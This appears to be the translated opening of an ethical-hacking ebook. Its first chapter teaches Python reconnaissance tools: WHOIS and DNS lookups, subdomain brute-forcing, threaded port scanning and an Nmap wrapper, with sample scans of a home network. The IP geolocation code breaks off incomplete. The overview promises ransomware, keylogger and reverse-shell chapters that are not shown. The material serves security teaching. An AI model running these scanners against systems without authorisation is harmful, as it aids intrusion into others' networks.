

# Python 道德黑客

从零开始，用 Python 构建你自己的黑客脚本与工具

![](img/34289ac1ca48c20ab28889d99565e5a4_0_0.png)

PYTHON 代码

## 关于作者

我是一名自学成才的 Python 程序员，热衷于构建自动化脚本和道德黑客工具，因为我对网络安全、网络爬虫以及所有与数据相关的事物都充满热情。我的真名是 Abdeladim Fadheli，网上广为人知的名字是 [Abdou Rockikz](https://example.com)。Abdou 是 Abdeladim 的简称，而 Rockikz 是我的化名；你可以叫我 Abdou！
我编程已有五年以上，主要学习 Python，我想我会永远沉浸其中。我制作这本电子书，旨在分享我所知道的关于 Python 与信息安全协同作用的知识。
如果您有任何疑问，请随时 [联系我](https://example.com)。

## 引言

道德黑客，也称为渗透测试，在当今互联的世界中是一个日益重要的领域。随着网络威胁的日益普遍，组织和个人需要技术娴熟的道德黑客，以帮助在恶意行为者利用之前识别和修复安全漏洞。Python 是一种高级、通用的解释型编程语言。它旨在高度可读且易于使用。如今，它广泛应用于数据科学、Web 开发、软件开发和道德黑客等多个领域。Python 的灵活性和简洁性使其成为构建自定义安全工具和执行渗透测试的理想选择。

## 声明与免责

作者对本书中讨论的工具或想法所造成的任何人员伤害和/或财产损失概不负责。我建议您在测试机上尝试本书中的工具，不要在您的数据上使用它们。在未获得许可之前，不要对任何目标使用任何脚本。

## 目标读者

本书面向希望在信息安全领域打造自己工具的 Python 程序员。如果你是一个完全的 Python 初学者，我建议你快速学习一个在线 Python 课程、阅读类似 [Python Crash Course](https://pythoncrashcourse.org/) 和 [Automating the Boring Stuff with Python](https://automatetheboringstuff.com/) 的书籍，或者观看免费的 YouTube 视频，例如 [FreeCodeCamp 的 Python 入门](https://www.youtube.com/watch?v=rfscVS0vtbw)。

如果你了解 Python 的基础知识，例如变量、条件、循环、函数和类，你就准备好开始了。

如果你觉得自己能够自信地完成本书中某些章节的程序，可以自由地跳过它们，继续下一章。事实上，你甚至可以以任意顺序从一个章节的某个部分跳到另一个章节的不同部分，你仍然可以希望能从本书中学到东西。

## 本书概览

本书分为五个主要章节：
第一章，我们开始构建关于域名和 IP 地址的信息收集工具，使用 WHOIS 数据库和 Nmap 等工具。
第二章，我们用 Python 创建一些有用的恶意软件：勒索软件、键盘记录器，以及一个高级反向 Shell，它可以截图、录制麦克风等。
第三章，深入探讨密码破解器以及如何使用 pikepdf、paramiko、ftplib 等库构建此类工具。
第四章，在本章中构建用于数字取证调查的工具。我们详细介绍如何从媒体文件和 PDF 文档中提取元数据。然后，我们还将了解如何从 Chrome 浏览器中提取 Cookie 和密码、在图像中隐藏数据等。
第五章，我们编写网络相关的渗透工具；我们严重依赖 Scapy 库来执行各种有趣的程序，如 ARP 欺骗、DNS 欺骗、SYN 洪水攻击等。
最后一章，我们构建一个高级的电子邮件爬虫，它可以爬取网站并提取电子邮件地址，将它们本地存储在一个文本文件中。

## 本书使用的工具

你可能已经下载了与本书一起提供的 hacking-tools.zip 文件，其中包含了这里构建的所有工具。
不过，该文件也可以在 [这个链接](this link) 下载，或者在 [GitHub](GitHub) 上找到一个仓库。你可以下载整个资料跟着操作，或者边读书边编写代码；尽管我推荐后者，但这完全取决于你。
在本书中构建每个工具之前，我都会概述需要安装的必要库；如果你通读全书，有时可能会觉得冗余。然而，这有益于那些从一个工具跳到另一个工具的人。
你的机器上必须安装 Python 3.8+ 并将其添加到 PATH 变量中。无论它运行的是 macOS、Windows 还是 Linux。我们将使用 3.8 或更高版本的原因如下：
我们将在一些脚本中使用 Walrus 运算符；它首次在 Python 3.8 中引入。
我们还会在本书中广泛使用 f-strings，它是在 Python 3.6 中添加的。
你可以使用任何你想要的代码编辑器。对我而言，我会推荐 VSCode。本书中代码片段的样式将采用 VSCode 默认主题。

## 第一章：信息收集

信息收集是从目标系统收集信息的过程。它是任何渗透测试或安全评估的第一步。在本章中，我们将涵盖以下主题：

提取域名信息 我们将使用 WHOIS 数据库和 DNS 枚举来提取域名信息。我们还将有机会使用 Python 的 requests 库构建一个子域名枚举工具。

提取 IP 地址信息 我们将使用 IPinfo 服务从 IP 地址获取地理位置信息。

端口扫描与枚举 首先，我们将构建一个简单的端口扫描器，然后深入研究一个基于线程（即更快）的端口扫描器，使用 sockets 库。之后，我们将使用 Python 的 Nmap 工具来枚举目标系统上的开放端口。

### 提取域名信息

域名是标识网络域名的字符串。它代表一个 IP 资源，例如托管网站的服务器或只是访问互联网的计算机。简单来说，我们熟知的域名就是人们在浏览器 URL 中输入以访问的网站地址。

要获取有关特定域名的信息，你必须使用 WHOIS。WHOIS 是一种查询和响应协议，常用于查询存储已注册域名的数据库。它保留并以人类可读的格式提供内容。

由于每个域名都在此数据库中注册，我们可以直接查询该数据库获取信息。我们可以使用 python-whois 库在 Python 中执行此操作，它极大地简化了这个过程。要安装它，打开终端或 cmd 并输入以下命令（你必须已安装 Python 3 并将其添加到 PATH 中）：

```bash
$ pip install python-whois requests
```

我们稍后还将使用 requests 来扫描子域名。

### 验证域名

在提取域名信息之前，我们必须知道该域名是否存在。以下函数可以很好地处理这一点：

```python
# domain_validator.py
import whois  # pip install python-whois
def is_registered(domain_name):
    """返回一个布尔值，指示 `domain_name` 是否已注册的函数"""
    try:
        w = whois.whois(domain_name)
    except Exception:
        return False
    else:
        return bool(w.domain_name)
```

我们使用 try、except 和 else 块来验证域名。whois 模块中的 whois() 函数接受域名作为第一个参数，如果成功，则返回 WHOIS 信息作为 whois.parser.WhoisCom 对象；如果域名不存在，则引发 whois.parser.PywhoisError 错误。因此，我们只需使用通用的 Python Exception 类捕获该异常，并在该情况下返回 False。否则，如果域名存在，我们用 bool() 函数包装域名，当对象包含内容（如我们的例子中的非空列表）时，该函数求值为 True。让我们尝试在一个存在的域名（如 google.com）上运行我们的函数，然后在一个假域名上重新运行：

```python
if __name__ == "__main__":
    print(is_registered("google.com"))
    print(is_registered("something-that-do-not-exist.com"))
```

保存文件并将其命名为 domain_validator.py，然后运行它：$ python domain_validator.py 输出：True False

正如预期！现在我们将在后续章节中使用此函数，仅提取已注册域名的信息。

### 提取域名WHOIS信息

在与先前 `domain_validator.py` 脚本相同的目录中，新建一个Python文件，将其命名为类似 `domain_whois.py` 的名称，并添加以下代码：

```python
import whois
from domain_validator import is_registered
domain_name = "google.com"
if is_registered(domain_name):
    whois_info = whois.whois(domain_name)
    
    # print the registrar
    print("Domain registrar:", whois_info.registrar)
    
    # print the WHOIS server
    print("WHOIS server:", whois_info.whois_server)
    
    # get the creation time
    print("Domain creation date:", whois_info.creation_date)
    
    # get expiration date
    print("Expiration date:", whois_info.expiration_date)
    
    # print all other info
    print(whois_info)
```

如果域名已注册，我们将进一步打印有关此域名最有用的信息，包括注册商（管理域名预订的公司，如GoDaddy、NameCheap等）、WHOIS服务器，以及域名的创建日期和过期日期。我们还会打印出所有提取的信息。尽管我强烈建议你亲自运行代码，但我也将在此分享我的输出结果：

```
Domain registrar: MarkMonitor, Inc.
WHOIS server: whois.markmonitor.com

Domain creation date: [datetime.datetime(1997, 9, 15, 4, 0), datetime.datetime(1997, 9, 15, 7, 0)]
Expiration date: [datetime.datetime(2028, 9, 14, 4, 0), datetime.datetime(2028, 9, 13, 7, 0)]
```

在打印 `whois_info` 对象时，你会发现许多我们未手动提取的信息，例如 `name_servers`、`emails`、`country` 等等。

### DNS枚举

DNS枚举是收集有关特定域名DNS配置信息的过程。这是最常见的一种侦察技术，可用于多种目的，例如识别名称服务器、了解特定域名使用的电子邮件服务等等。

我们将使用Python中的 `dnspython` 库来帮助我们方便地执行DNS查询并解析响应。让我们安装它：

```bash
pip install dnspython
```

库安装完成后，新建一个Python文件 `dns_enumeration.py`，并添加以下内容：

```python
import dns.resolver

# Set the target domain and record type
target_domain = "thepythoncode.com"
record_types = ["A", "AAAA", "CNAME", "MX", "NS", "SOA", "TXT"]

# Create a DNS resolver
resolver = dns.resolver.Resolver()
for record_type in record_types:
    # Perform DNS lookup for the target domain and record type
    try:
        answers = resolver.resolve(target_domain, record_type)
    except dns.resolver.NoAnswer:
        continue
    
    # Print the DNS records found
    print(f"DNS records for {target_domain} ({record_type}):")
    for rdata in answers:
        print(rdata)
```

我们指定了最常见的DNS记录类型：A、AAAA、CNAME、MX、NS、SOA 和 TXT。你可以查看[这个维基百科页面](https://en.wikipedia.org/wiki/List_of_DNS_record_types)来了解所有可用的DNS记录及其功能。我们创建 `Resolver` 对象，并使用 `resolve()` 方法，该方法接受目标域名和记录类型来提取DNS信息。

以下是我的输出结果：

```
DNS records for thepythoncode.com (A):
99.81.207.218
52.19.6.38
34.247.123.251
DNS records for thepythoncode.com (MX):
thepythoncode-com.mail.protection.outlook.com.
DNS records for thepythoncode.com (NS):
sparrow.ezoicns.com.
siamise.ezoicns.com.
giraffe.ezoicns.com.
manatee.ezoicns.com.
DNS records for thepythoncode.com (SOA):
giraffe.ezoicns.com. awsdns-hostmaster.amazon.com. 1 7200 900 1209600 86400
DNS records for thepythoncode.com (TXT):
"v=spf1 include:spf.protection.outlook.com -all"
"NETORGFT 5410317.onmicrosoft.com"
"google-site-verification=yJTOgIk39vl3779N3QhPF-mAR36QE00J6LdXHeID4fM"
```

太棒了！这里有大量有用的信息：

我们可以看到A记录将该域名映射到了三个不同的IP地址。然后我们可以使用IPInfo之类的服务来进一步了解这些IP地址（我们将在下一节中看到）。

MX（邮件交换）记录用于标识负责处理该域名传入电子邮件的服务器。在我们的情况下，我们清楚地看到该域名正在使用Outlook服务。

对于NS（名称服务器）记录，列出了四个不同的名称服务器。NS记录标识负责处理该域名DNS查询的DNS服务器。换句话说，当客户端（如普通Web浏览器）想要查找该域名的IP地址时，它将向这些DNS服务器之一查询信息。

SOA（授权区域起始）记录包含有关该区域的管理信息以及DNS配置的其他信息，例如DNS记录的生存时间。

最后，TXT记录存储与域名关联的任意文本数据。在我们的情况下，它们包含各种验证码和其他信息，这些信息被不同的服务用来验证它们是否有权访问该域名。例如，`google-site-verification` 记录由Google使用，用于验证网站所有者是否有权为其域名访问Google服务。

TXT类型中的SPF（发件人策略框架）记录有助于防止电子邮件垃圾邮件和欺骗，因为它们包含给接收邮件服务器的指令，说明哪些服务器被允许为特定域名发送电子邮件。

### 扫描子域名

简单来说，子域名是另一个域名的一部分。例如，Google有Google Docs应用，该应用的URL结构是 [https://docs.google.com](https://docs.google.com)。因此，这是原始 `google.com` 域名的一个子域名。

找到特定网站的所有子域名可以让你探索其整个域名基础设施。作为渗透测试人员，此工具对于信息收集非常方便。

我们将在此使用的技术是字典攻击；换句话说，我们将测试该特定域名的所有常见子域名。每当我们从服务器收到响应，那就表明该子域名是存在的。

要开始使用该工具，我们必须安装 `requests` 库（如果你尚未安装）：

```bash
pip install requests
```

创建一个新的Python文件 `subdomain_scanner.py`，并添加以下内容：

```python
import requests
# the domain to scan for subdomains
domain = "google.com"
```

现在我们需要一个庞大的子域名列表来进行扫描。我使用了一个包含100个子域名的列表仅用于演示，但在现实世界中，如果你想发现所有子域名，必须使用更大的列表。查看[这个GitHub仓库](https://github.com)，其中包含多达10K个子域名。

从该仓库中获取一个文本文件，并将其以 `subdomains.txt` 为名放在当前目录下。如前所述，在我的例子中，我使用了[这个100个子域名的列表](https://github.com)。

让我们读取这个子域名列表文件：

```python
# read all subdomains
with open("subdomains.txt") as file:
    # read all content
    content = file.read()
    # split by new lines
    subdomains = content.splitlines()
```

我们使用Python内置的 `open()` 函数打开文件；然后从文件对象调用 `read()` 方法加载内容，接着我们简单地使用 `splitlines()` 字符串操作来创建一个包含所有行（在我们的情况下是子域名）的Python列表。

如果你不确定 `with` 语句的作用，它只是帮助我们在退出 `with` 块时自动关闭文件，因此代码看起来更整洁。

现在 `subdomains` 列表包含了我们想要测试的子域名。让我们开始循环：

```python
# a list of discovered subdomains
discovered_subdomains = []
for subdomain in subdomains:
    # construct the url
    url = f"http://{subdomain}.{domain}"
    try:
        # if this raises an ERROR, that means the subdomain does not exist
        requests.get(url)
    except requests.ConnectionError:
        # if the subdomain does not exist, just pass, print nothing
        pass
    else:
        print("[+] Discovered subdomain:", url)
```# 整合所有功能

现在我们已经获得了获取域名 WHOIS 信息和发现子域名的代码，让我们编写一个能够完成所有这些操作的单一 Python 脚本：

```python
import requests
import whois
import dns.resolver
import argparse

def is_registered(domain_name):
    """
    返回布尔值的函数，指示
    `domain_name` 是否已注册
    """
    try:
        w = whois.whois(domain_name)
    except Exception:
        return False
    else:
        return bool(w.domain_name)

def get_discovered_subdomains(domain, subdomain_list, timeout=2):
    # 已发现的子域名列表
    discovered_subdomains = []
    for subdomain in subdomain_list:
        # 构造 URL
        url = f"http://{subdomain}.{domain}"
        try:
            # 如果引发连接错误，则意味着子域名不存在
            requests.get(url, timeout=timeout)
        except requests.ConnectionError:
            # 如果子域名不存在，则跳过，不打印任何内容
            pass
        else:
            print("[+] 已发现子域名:", url)
            # 将发现的子域名添加到我们的列表
            discovered_subdomains.append(url)
    return discovered_subdomains

def resolve_dns_records(target_domain):
    """为 `target_domain` 解析 DNS 记录的函数"""
    # 要解析的记录类型列表
    record_types = ["A", "AAAA", "CNAME", "MX", "NS",
                    "SOA", "TXT"]
    # 创建 DNS 解析器
    resolver = dns.resolver.Resolver()
    for record_type in record_types:
        # 执行目标域名和记录类型的 DNS 查询
        try:
            answers = resolver.resolve(target_domain, record_type)
        except dns.resolver.NoAnswer:
            continue
        # 打印找到的 DNS 记录
        print(f"{target_domain} 的 DNS 记录 ({record_type}):")
        for rdata in answers:
            print(rdata)

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="域名信息提取器，使用 WHOIS 数据库并扫描子域名")
    parser.add_argument("domain", help="不带 http(s) 的域名")
    parser.add_argument("-t", "--timeout", type=int, default=2,
                        help="连接超时时间（秒），默认为 2")
    parser.add_argument("-s", "--subdomains", default="subdomains.txt",
                        help="包含要扫描的子域名列表的文件路径，默认为 subdomains.txt")
    parser.add_argument("-o", "--output",
                        help="生成的已发现子域名的输出文件路径，默认为 {domain}-subdomains.txt")
    # 解析命令行参数
    args = parser.parse_args()
    if is_registered(args.domain):
        whois_info = whois.whois(args.domain)
        # 打印注册商
        print("域名注册商:", whois_info.registrar)
        # 打印 WHOIS 服务器
        print("WHOIS 服务器:", whois_info.whois_server)
        # 获取创建时间
        print("域名创建日期:", whois_info.creation_date)
        # 获取过期日期
        print("过期日期:", whois_info.expiration_date)
        # 打印所有其他信息
        print(whois_info)
    print("=" * 50, "DNS 记录", "=" * 50)
    resolve_dns_records(args.domain)
    print("=" * 50, "扫描子域名", "=" * 50)
    # 读取所有子域名
    with open(args.subdomains) as file:
        # 读取所有内容
        content = file.read()
        # 按换行符分割
        subdomains = content.splitlines()
    discovered_subdomains = get_discovered_subdomains(args.domain, subdomains, args.timeout)
    # 使已发现子域名的文件名依赖于域名
    discovered_subdomains_file = f"{args.domain}-subdomains.txt"
    # 将已发现的子域名保存到文件中
    with open(discovered_subdomains_file, "w") as f:
        for subdomain in discovered_subdomains:
            print(subdomain, file=f)
```

这段代码就是我们在整个部分所做的全部工作：我们已经将子域名扫描器包装在一个函数中，该函数接受目标域名、要扫描的子域名列表和超时秒数。

我们还将 DNS 枚举脚本包装在一个函数中，以便在主代码中使用。我们使用 `argparse` 模块来解析从命令行传递的参数。你可以传递并验证它们。

### 运行代码

我已将文件保存为 `domain_info_extractor.py`。让我们运行一下：

```bash
$ python domain_info_extractor.py google.com
```

这将首先获取 WHOIS 信息，然后发现子域名。如果你觉得有点慢，可以减少超时时间，比如一秒：

```bash
$ python domain_info_extractor.py google.com -t 1
```

你可以将子域名列表更改为一个更大的列表：

```bash
$ python domain_info_extractor.py google.com -t 1 --subdomains subdomains-10000.txt
```

由于这是一本实践指南，一个不错的挑战是将快速子域名扫描器与这个组合的 `domain_info_extractor.py` 脚本合并，创建一个强大的脚本，该脚本可以快速扫描子域名并同时检索域名信息。

### IP 地址地理定位

用于信息收集的 IP 地理定位是信息安全中非常常见的任务。它用于收集有关访问系统用户的信息，例如国家、城市、地址，甚至可能是经纬度。

在本节中，我们将使用 Python 执行 IP 地理定位。执行此类任务的方法有很多，但最常见的是使用 [IPinfo 服务](https://ipinfo.io/)。

如果你想跟随操作，你应该前往 IPinfo 注册一个账户。值得注意的是，该服务的免费版本限制为每月 50,000 次请求，所以这对我们来说绰绰有余。注册后，你可以转到仪表板并获取你的访问令牌。

要在 Python 中使用 ipinfo.io，我们首先需要安装其包装器：

```bash
$ pip install ipinfo
```

打开一个名为 `get_ip_info.py` 的新 Python 文件，并添加以下代码：

```python
import ipinfo
import sys

# 从命令行获取 IP 地址
try:
    ip_address = sys.argv[1]
```

#### 端口扫描

端口扫描是用于确定网络设备（无论是服务器、路由器还是普通计算机）上哪些端口处于开放状态的一种方法。端口扫描器只是一个用于探测主机开放端口的脚本或程序。

在本节中，你将使用 Python 的 socket 库创建自己的端口扫描器。这个简单端口扫描器背后的基本思想是尝试通过一系列端口连接到特定主机（网站、服务器或任何连接到互联网/网络的设备）。如果成功建立了连接，则说明该端口是开放的。

例如，当你访问一个网站时，你已经通过端口 80 与它建立了连接。类似地，这个脚本将尝试连接到主机，但在多个端口上进行。这些工具对黑客和渗透测试人员很有用，因此切勿在未获许可测试的主机上使用此工具！

#### 简单端口扫描器

让我们开始创建一个 Python 简单版的端口扫描器。我们将在此脚本中以彩色打印输出，需要安装 colorama：

```
$ pip install colorama
```

打开一个新的 Python 文件，命名为 `port_scanner.py`：

```python
import socket  # 用于连接
from colorama import init, Fore

# 一些颜色
init()
GREEN = Fore.GREEN
RESET = Fore.RESET
GRAY = Fore.LIGHTBLACK_EX
```

socket 模块提供套接字操作、用于网络相关任务的功能等。它们在互联网上被广泛使用，因为它们是任何网络连接的基础。任何网络通信都通过套接字进行。更多详细信息请参阅 Python 官方文档。

让我们定义一个负责确定端口是否开放的函数：

```python
def is_port_open(host, port):
    """确定 `host` 的 `port` 端口是否开放"""
    # 创建一个新套接字
    s = socket.socket()
    try:
        # 尝试使用该端口连接到主机
        s.connect((host, port))
        # 如果你想稍微快一点（但精度降低），可以设置超时
        s.settimeout(0.2)
    except:
        # 无法连接，端口关闭
        return False
    else:
        # 连接已建立，端口开放！
        return True
    finally:
        s.close()
```

`s.connect((host, port))` 函数尝试使用 `(host, port)` 元组将套接字连接到远程地址；当连接失败时会引发异常，这就是为什么我们将该行代码包装在 try-except 块中，这样每当引发异常时，就表明端口关闭，否则就是开放。

现在让我们使用上面的函数并遍历一系列端口：

```python
# 从用户获取主机
host = input("Enter the host: ")

# 遍历端口，从 1 到 1024
for port in range(1, 1025):
    if is_port_open(host, port):
        print(f" {GREEN}[+] {host} : {port} is open {RESET}")
    else:
        print(f" {GRAY}[!] {host} : {port} is closed {RESET}", end=" \r ")
```

上面的代码将扫描从 1 到 1024 的端口，你可以根据需要将范围更改为 65535（最大可能的端口号），但这将需要更长时间才能完成。

你会立即注意到运行时脚本相对较慢。如果我们设置大约 200 毫秒的超时（使用 `settimeout(0.2)` 方法），我们可以解决这个问题。然而，这可能会降低侦察的准确性，特别是当你的延迟相当高时。因此，我们需要一种更好的方法来加速此过程。

#### 快速端口扫描器

现在让我们将简单的端口扫描器提升到一个更高的水平。在本节中，我们将编写一个线程化的端口扫描器，可以同时扫描 200 个或更多端口。

打开一个新的 Python 文件，命名为 `fast_port_scanner.py` 并跟随操作。下面的代码是我们之前看到的相同函数，负责扫描单个端口。由于我们使用线程，我们需要使用锁，以便一次只有一个线程可以打印。否则，我们将弄乱输出，无法读取任何有用信息：

```python
import argparse
import socket  # 用于连接
from colorama import init, Fore
from threading import Thread, Lock
from queue import Queue

# 一些颜色
init()
GREEN = Fore.GREEN
RESET = Fore.RESET
GRAY = Fore.LIGHTBLACK_EX

# 线程数，请随意调整此参数
N_THREADS = 200

# 线程队列
q = Queue()
print_lock = Lock()

def port_scan(port):
    """扫描全局变量 `host` 的一个端口"""
    try:
        s = socket.socket()
        s.connect((host, port))
    except:
        with print_lock:
            print(f" {GRAY}{host:15} : {port:5}  is closed  {RESET}", end=' \r ')
    else:
        with print_lock:
            print(f" {GREEN}{host:15} : {port:5}  is open     {RESET}")
    finally:
        s.close()
```

所以这次，函数不返回任何东西；我们只想打印端口是否开放（当然你可以随意更改）。

我们使用了内置队列模块中的 `Queue()` 类，它将帮助我们消费端口，下面的两个函数用于生产端口号并填充队列，以及使用线程来消费它们：

```python
def scan_thread():
    global q
    while True:
        # 从队列获取端口号
        worker = q.get()
        # 扫描该端口号
        port_scan(worker)
        # 告诉队列该端口的扫描已完成
        q.task_done()

def main(host, ports):
    global q

    for t in range(N_THREADS):
        # 对于每个线程，启动它
        t = Thread(target=scan_thread)
        # 当我们将 daemon 设置为 true 时，该线程将在主线程结束时结束
        t.daemon = True
        # 启动守护线程
        t.start()

    for worker in ports:
        # 对于每个端口，将该端口放入队列以开始扫描
        q.put(worker)

    # 等待线程（端口扫描器）完成
    q.join()
```

`scan_thread()` 函数的工作是从队列中获取端口号，扫描它，并将其添加到已完成的任务中，而 `main()` 函数负责用端口号填充队列并生成 `N_THREADS` 个线程来消费它们。

注意 `q.get()` 将会阻塞，直到队列中有可用的单个项目。`q.put()` 将单个项目放入队列，而 `q.join()` 等待所有守护线程完成（即，直到队列为空）。

最后，让我们创建一个简单的参数解析器，以便我们可以从命令行传递主机和端口号范围：

```python
if __name__ == "__main__":
    # 解析传递的一些参数
    parser = argparse.ArgumentParser(description="Fast port scanner")
    parser.add_argument("host", help="Host to scan.")
    parser.add_argument("--ports", "-p", dest="port_range", default="1-65535", help="Port range to scan, default is 1-65535 (all ports)")
    args = parser.parse_args()
    host, port_range = args.host, args.port_range
    start_port, end_port = port_range.split("-")
    start_port, end_port = int(start_port), int(end_port)
    ports = [p for p in range(start_port, end_port)]
    main(host, ports)
```

以下是我尝试扫描家用路由器时的屏幕截图：

#### 端口扫描

root@rockikz:~# python3 fast_port_scanner.py 192.168.1.1 --ports 1-5000
192.168.1.1 : 21 is open
192.168.1.1 : 22 is open
192.168.1.1 : 23 is open
192.168.1.1 : 53 is open
192.168.1.1 : 80 is open
192.168.1.1 : 139 is open
192.168.1.1 : 445 is open
192.168.1.1 : 1900 is open
root@rockikz:~#

太棒了！它在不到2秒的时间内就完成了5000个端口的扫描！你可以使用默认范围（1到65535），这将需要几秒到几分钟的时间来完成。

如果你看到你的扫描器卡在某个端口上，这表明你需要减少线程数。如果你探测的服务器延迟较高，你应该将`N_THREADS`减少到100、50甚至更低；尝试调整这个参数。

端口扫描在许多情况下都很有用。授权的渗透测试人员可以使用此工具查看哪些端口是开放的，揭示潜在安全设备（如防火墙）的存在，并测试网络安全性和机器的强度。

它也是黑客寻找弱点以获取目标机器访问权限的常用侦察工具。大多数渗透测试人员经常使用Nmap来扫描端口，因为它不仅提供端口扫描，还显示正在运行的服务和操作系统，以及更多高级技术。在下一节中，我们将使用Nmap及其Python包装器进行高级端口扫描。

#### 使用Nmap进行端口扫描

在本节中，我们将编写一个Python脚本，使用Nmap工具扫描端口、显示特定端口上运行的服务等。

首先，你必须先安装Nmap程序，你可以从[这里](https://nmap.org/download.html)下载。根据你的操作系统下载相应的文件。如果你使用的是Kali Linux，则无需安装，因为它已预装在你的机器上。我个人在Windows上安装时没有遇到任何问题。只需确保同时安装Npcap。

安装Nmap后，安装Python包装器：

```
$ pip install python-nmap
```

打开一个名为`nmap_port_scanner.py`的新Python文件，并导入以下内容：

```
import nmap, sys
```

我们将使用内置的[sys模块](https://docs.python.org/3/library/sys.html)从命令行获取主机：

```
# 从命令行参数获取目标主机
target = sys.argv[1]
```

接下来，让我们初始化Nmap端口扫描器并开始扫描目标：

```
# 初始化Nmap端口扫描器
nm = nmap.PortScanner()
print("[*] Scanning...")
```

```
# 扫描我的路由器
nm.scan(target)
```

扫描完成后，我们打印一些扫描统计信息和使用Nmap命令的等效命令：

```
# 获取扫描统计信息
scan_stats = nm.scanstats()
print(f"[{scan_stats['timestr']}] Elapsed: {scan_stats['elapsed']}s\n"
      f"Up hosts: {scan_stats['uphosts']} Down hosts: {scan_stats['downhosts']}\n"
      f"Total hosts: {scan_stats['totalhosts']}")
equivalent_commandline = nm.command_line()
print(f"[*] Equivalent command: {equivalent_commandline}")
```

接下来，让我们提取所有目标主机并遍历它们：

```
# 获取所有已扫描的主机
hosts = nm.all_hosts()
for host in hosts:
    # 获取主机名
    hostname = nm[host].hostname()
```

```
    # 获取地址
    addresses = nm[host].get("addresses")
```

```
    # 获取IPv4地址
    ipv4 = addresses.get("ipv4")
```

```
    # 获取此主机的MAC地址
    mac_address = addresses.get("mac")
```

```
    # 如果可用，提取厂商信息
    vendor = nm[host].get("vendor")
```

对于每个扫描的主机，我们提取主机名、IP和MAC地址，以及厂商详情。现在让我们获取TCP和UDP开放端口：

```
    # 获取开放的TCP端口
    open_tcp_ports = nm[host].all_tcp()
```

```
    # 获取开放的UDP端口
    open_udp_ports = nm[host].all_udp()
```

```
    # 打印详情
    print("=" * 30, host, "=" * 30)
    print(f"Hostname: {hostname}  IPv4: {ipv4}  MAC: {mac_address}")
    print(f"Vendor: {vendor}")
    if open_tcp_ports or open_udp_ports:
        print("-" * 30, "Ports Open", "-" * 30)
        for tcp_port in open_tcp_ports:
            # 获取该端口的所有可用详情
            port_details = nm[host].tcp(tcp_port)
            port_state = port_details.get("state")
            port_up_reason = port_details.get("reason")
            port_service_name = port_details.get("name")
            port_product_name = port_details.get("product")
            port_product_version = port_details.get("version")
            port_extrainfo = port_details.get("extrainfo")
            port_cpe = port_details.get("cpe")
            print(f"TCP Port: {tcp_port} Status: {port_state} Reason: {port_up_reason}")
            print(f"Service: {port_service_name} Product: {port_product_name} Version: {port_product_version}")
            print(f"Extra info: {port_extrainfo} CPE: {port_cpe}")
            print("-" * 50)
        if open_udp_ports:
            print(open_udp_ports)
```

很好，我们可以简单地使用`all_tcp()`方法获取TCP开放端口。之后，我们遍历所有开放端口并打印各种信息，例如使用的服务及其版本等。你也可以对UDP端口执行相同操作。以下是扫描我的家庭网络时的示例输出：

```
[*] Scanning...
[Wed Jul 20 17:04:28 2022] Elapsed: 198.11s  Up hosts: 4
Down hosts: 252  Total hosts: 256
[*] Equivalent command: nmap -oX - -sV 192.168.1.1/24
======================================== 192.168.1.1 ========================================
Hostname:  IPv4: 192.168.1.1  MAC: 68:FF:7B:B7:83:BE
Vendor: { '68:FF:7B:B7:83:BE': 'Tp-link Technologies' }
--- ----------------------- Ports Open -----------------------

TCP Port: 21  Status: open  Reason: syn-ack
Service: ftp  Product: vsftpd  Version: 2.0.8 or later
Extra info:  CPE: cpe:/a:vsftpd:vsftpd
--- ----------------------------------------

TCP Port: 22  Status: open  Reason: syn-ack
Service: ssh  Product: Dropbear sshd  Version: 2012.55
Extra info: protocol 2.0  CPE: cpe:/o:linux:linux_kernel
--- ------------------------------

TCP Port: 23  Status: open  Reason: syn-ack
Service: telnet  Product:   Version: 
Extra info:   CPE: 
--- ------------------------------

TCP Port: 53  Status: open  Reason: syn-ack
Service: domain  Product: dnsmasq  Version: 2.67
Extra info:   CPE: cpe:/a:thekelleys:dnsmasq:2.67
--- ------------------------------

TCP Port: 80  Status: open  Reason: syn-ack
Service: http  Product:   Version: 
Extra info:   CPE: 
--- -------------------------------------------

TCP Port: 139  Status: open  Reason: syn-ack
Service: netbios-ssn  Product: Samba smbd  Version: 3.X - 4.X
Extra info: workgroup: WORKGROUP  CPE: cpe:/a:samba:samba
--- -------------------------------------------

TCP Port: 445  Status: open  Reason: syn-ack
Service: netbios-ssn  Product: Samba smbd  Version: 3.X - 4.X
Extra info: workgroup: WORKGROUP  CPE: cpe:/a:samba:samba
--- -------------------------------------------

TCP Port: 1900  Status: open  Reason: syn-ack
Service: upnp  Product: Portable SDK for UPnP devices  Version: 1.6.19
Extra info: Linux 3.4.11-rt19; UPnP 1.0  CPE: cpe:/o:linux:linux_kernel:3.4.11-rt19

TCP Port: 8200  Status: open  Reason: syn-ack
Service: upnp  Product: MiniDLNA  Version: 1.1.4
Extra info: Linux 2.6.32-71.el6.i686; DLNADOC 1.50; UPnP 1.0
CPE: cpe:/o:linux:linux_kernel:2.6.32

TCP Port: 20005  Status: open  Reason: syn-ack
Service: btx  Product:  Version: 
Extra info:  CPE: 

========================== 192.168.1.103 ==========================
Hostname: oldpc.me  IPv4: 192.168.1.103  MAC: CA:F7:0A:7E:84:7D
Vendor: {}

========================== 192.168.1.106 ==========================
Hostname:   IPv4: 192.168.1.106  MAC: 04:A2:22:95:7A:Co
Vendor: { '04:A2:22:95:7A:Co': 'Arcadyan' }

================================ 192.168.1.109 ================================
Hostname:   IPv4: 192.168.1.109  MAC: None
Vendor: {}
--- ------------------- Ports Open -------------------
TCP Port: 135  Status: open  Reason: syn-ack
Service: msrpc  Product: Microsoft Windows RPC  Version: 
Extra info:   CPE: cpe:/o:microsoft:windows
--- ------------------- 
TCP Port: 139  Status: open  Reason: syn-ack
Service: netbios-ssn  Product: Microsoft Windows netbios-ssn
Version: 
Extra info:   CPE: cpe:/o:microsoft:windows
--- ------------------- 
TCP Port: 5432  Status: open  Reason: syn-ack
Service: postgresql  Product: PostgreSQL DB  Version: 9.6.0
```

### 章节总结

在本章中，我们成功创建了在信息收集阶段可以使用的多种实用工具。我们首先通过WHOIS数据库和DNS枚举提取了域名相关信息，接着构建了一个简单的子域名扫描器。随后，我们创建了一个可用于提取IP地址地理位置信息的工具。最后，我们编写了三个端口扫描脚本：第一个是简单的端口扫描器，第二个是多线程端口扫描器，第三个是基于Nmap的扫描器，它不仅能扫描端口，还能获取运行在这些端口上的服务的各种信息。

